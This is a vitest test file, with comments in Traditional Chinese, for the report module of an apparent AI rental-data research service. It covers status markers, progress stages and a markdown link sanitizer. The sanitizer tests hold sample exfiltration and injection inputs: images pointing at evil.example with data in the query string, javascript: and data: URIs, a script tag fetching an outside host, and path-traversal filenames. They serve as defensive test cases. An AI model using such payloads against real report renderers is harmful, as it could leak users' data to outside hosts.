import { describe, expect, it } from "vitest";
import { firstLine, safeFileName, sanitizeReport, statusFromMessage } from "../src/report";

const BASE = "https://ask-twrh.ddio.io";
const clean = (md: string, files: string[] = ["fig-1.png", "method.md"]) => sanitizeReport(md, "q-abc", BASE, files);

describe("狀態判讀", () => {
  it("照第一行的標記", () => {
    expect(statusFromMessage("【完成】\n報告在 report.md", "end_turn")).toBe("done");
    expect(statusFromMessage("  【等你回答】你要看哪個縣市？", "end_turn")).toBe("waiting");
    expect(statusFromMessage("【做不出來】資料沒有這個欄位", "end_turn")).toBe("cannot");
    expect(statusFromMessage("【範圍外】", "end_turn")).toBe("out_of_scope");
    expect(statusFromMessage("【中止】查不到資料工具", "end_turn")).toBe("aborted");
  });
  it("花費到上限優先於標記；沒標記當成等你回答；沒有任何訊息是出錯", () => {
    expect(statusFromMessage("【完成】", "budget_reached")).toBe("over_budget");
    expect(statusFromMessage("我有幾個問題想先確認", "end_turn")).toBe("waiting");
    expect(statusFromMessage(null, "end_turn")).toBe("error");
    // 標記要在開頭：內文引用到「【完成】」不算
    expect(statusFromMessage("前面說的【完成】其實還沒", "end_turn")).toBe("waiting");
  });
  it("進度句只取第一行並截短", () => {
    expect(firstLine("第一行\n第二行")).toBe("第一行");
    expect(firstLine("長".repeat(300)).length).toBe(161);
  });
});

describe("報告的連結過濾", () => {
  it("自己案件的圖改成要登入的檔案網址", () => {
    expect(clean("![圖一](fig-1.png)")).toBe(`![圖一](${BASE}/files/q-abc/fig-1.png)`);
    expect(clean("![圖一](./fig-1.png)")).toBe(`![圖一](${BASE}/files/q-abc/fig-1.png)`);
    expect(clean("[算法](method.md)")).toBe(`[算法](${BASE}/files/q-abc/method.md)`);
  });
  it("外部圖片一律拿掉（不讓讀報告的程式替人把資料帶出去）", () => {
    expect(clean("![x](https://evil.example/p.png?d=0912345678)")).toBe("（圖已移除：x）");
    expect(clean("![](https://evil.example/p.png)")).toBe("（圖已移除）");
    expect(clean("![x](not-mine.png)")).toBe("（圖已移除：x）");
    expect(clean("![x](../../other/fig-1.png)")).toBe("（圖已移除：x）");
    // 就算網域在允許名單，圖片也不留
    expect(clean("![x](https://img1.591.com.tw/a.jpg)")).toBe("（圖已移除：x）");
  });
  it("連結只留 591、臉書、GitHub 與自己的網域，其餘留文字", () => {
    expect(clean("[物件](https://rent.591.com.tw/12345)")).toBe("[物件](https://rent.591.com.tw/12345)");
    expect(clean("[貼文](https://www.facebook.com/groups/1/posts/2)")).toContain("facebook.com");
    expect(clean("[說明](https://rentalhouse.g0v.ddio.io/about-data-set/1.1)")).toContain("ddio.io");
    expect(clean("[點我](https://evil.example/?q=secret)")).toBe("點我");
    expect(clean("[點我](javascript:alert(1))")).not.toContain("javascript:");
    expect(clean("[點我](https://591.com.tw.evil.example/)")).toBe("點我");
    expect(clean("[點我](https://evil.example/ \"標題\")")).toBe("點我");
  });
  it("裸網址、角括號網址、參照式連結、原始 HTML", () => {
    expect(clean("見 https://evil.example/x?d=1 說明")).toBe("見 （連結已移除） 說明");
    expect(clean("見 https://rent.591.com.tw/1 說明")).toBe("見 https://rent.591.com.tw/1 說明");
    expect(clean("<https://evil.example/x>")).not.toContain("evil.example");
    expect(clean("[a][1]\n\n[1]: https://evil.example/x")).not.toContain("evil.example");
    expect(clean('<img src="https://evil.example/x.png">')).not.toContain("<img");
    expect(clean("<script>fetch('//evil.example')</script>")).not.toContain("<script");
    expect(clean("租金 < 10000 且坪數 > 5")).toBe("租金 < 10000 且坪數 > 5");
  });
  it("檔名只收單純的名字", () => {
    expect(safeFileName("report.md")).toBe(true);
    expect(safeFileName("fig-1.png")).toBe(true);
    for (const bad of ["../x", "a/b.png", "", ".env", "a..b", "x".repeat(100), "a b.png", "%2e%2e"]) {
      expect(safeFileName(bad), bad).toBe(false);
    }
  });
});

import { progressNotes, stageOf } from "../src/report";

describe("進度", () => {
  const msg = (text: string, t = "2027-01-02T06:42:58Z") => ({ type: "agent.message", processed_at: t, content: [{ type: "text", text }] });
  const q = { type: "agent.mcp_tool_use", name: "query" };
  it("進度句取每則訊息的第一行", () => {
    const notes = progressNotes([{ type: "user.message" }, msg("先做事前評估\n細節"), q, msg("接著計算")]);
    expect(notes.map((n) => n.text)).toEqual(["先做事前評估", "接著計算"]);
  });
  it("階段照事件推，追問後重新算", () => {
    expect(stageOf([{ type: "user.message" }, msg("a"), q])).toBe("事前評估");
    expect(stageOf([{ type: "user.message" }, q, q, q])).toBe("查資料與計算");
    expect(stageOf([{ type: "user.message" }, q, q, q, { type: "session.thread_created" }])).toBe("盲點檢查");
    const write = { type: "agent.tool_use", name: "write", input: { path: "/mnt/session/outputs/report.md" } };
    expect(stageOf([{ type: "user.message" }, q, { type: "session.thread_created" }, write])).toBe("寫報告");
    expect(stageOf([{ type: "user.message" }, write, { type: "user.message" }, q])).toBe("事前評估");
  });
});

import { seedMessage, stripMarker } from "../src/report";

describe("探索與定稿", () => {
  it("探索的標記與去標記", () => {
    expect(statusFromMessage("【探索】\n台北市 1,234 筆", "end_turn")).toBe("explored");
    expect(stripMarker("【探索】\n台北市 1,234 筆")).toBe("台北市 1,234 筆");
    expect(stripMarker("沒有標記")).toBe("沒有標記");
    expect(stageOf([{ type: "user.message" }], "explore")).toBe("探索中");
  });
  it("每輪開場訊息：第一輪沒有筆記；探索不帶工作紀錄；定稿兩樣都帶", () => {
    const first = seedMessage({ budgetCents: 800, kind: "explore", question: " 台北套房租金？ " });
    expect(first).toBe("【上限 US$8.00】\n\n【模式：探索】\n\n【這一輪的問題】\n台北套房租金？");
    const explore = seedMessage({ budgetCents: 650, kind: "explore", notes: "筆記", methods: "SQL", question: "改看新北" });
    expect(explore).toContain("【案件筆記】\n筆記\n【案件筆記結束】");
    expect(explore).not.toContain("工作紀錄");
    const report = seedMessage({ budgetCents: 500, kind: "report", notes: "筆記", methods: "SQL", question: "定稿" });
    expect(report).toContain("【模式：定稿】");
    expect(report).toContain("【前幾輪的工作紀錄】\nSQL\n【工作紀錄結束】");
    expect(report.indexOf("【這一輪的問題】")).toBeGreaterThan(report.indexOf("【工作紀錄結束】"));
  });
});

describe("連結過濾：繞過寫法", () => {
  const cases: [string, string][] = [
    ["單引號標題的 javascript", "[x](javascript:alert`1` 't')"],
    ["括號標題", "[x](javascript:alert`1` (t))"],
    ["沒有協定的外站圖", "![x](//evil.example/a.png 't')"],
    ["沒有協定的外站連結", "[x](//evil.example/)"],
    ["巢狀括號", "[a [b] c](https://evil.example/)"],
    ["巢狀括號加 javascript", "[a [b] c](javascript:alert(1))"],
    ["data 網址", "[x](data:text/html;base64,PHNjcmlwdD4=)"],
    ["大寫協定", "[x](JAVASCRIPT:alert(1))"],
    ["大寫 HTTP 裸網址", "見 HTTPS://evil.example/x"],
    ["角括號目標", "[x](<javascript:alert(1)>)"],
    ["參照式", "[x][r]\n\n[r]: javascript:alert(1)"],
    ["圖片夾在連結裡", "[![a](https://evil.example/i.png)](https://evil.example/)"],
    ["相對路徑連到別的案件", "[x](/files/q-other/report.md)"],
    ["處理指令", "<?xml-stylesheet href='//evil.example'?>"],
  ];
  for (const [name, md] of cases) {
    it(name, () => {
      const out = clean(md);
      expect(out).not.toMatch(/\]\((?!https:\/\/ask-twrh\.ddio\.io\/files\/q-abc\/|#)[^)]/);   // 沒有留下不合格的連結語法
      expect(out.toLowerCase()).not.toContain("evil.example/i.png)");
      expect(out).not.toMatch(/^\s*\[r\]:/m);
      expect(out).not.toMatch(/<[a-zA-Z?!/]/);
    });
  }
  it("合格的照樣留著，重複過濾結果不變", () => {
    const md = "![圖](fig-1.png) [算法](method.md) [物件](https://rent.591.com.tw/1) [段落](#結論)";
    const once = clean(md);
    expect(once).toContain("![圖](https://ask-twrh.ddio.io/files/q-abc/fig-1.png)");
    expect(once).toContain("[物件](https://rent.591.com.tw/1)");
    expect(once).toContain("[段落](#結論)");
    expect(clean(once)).toBe(once);
  });
});
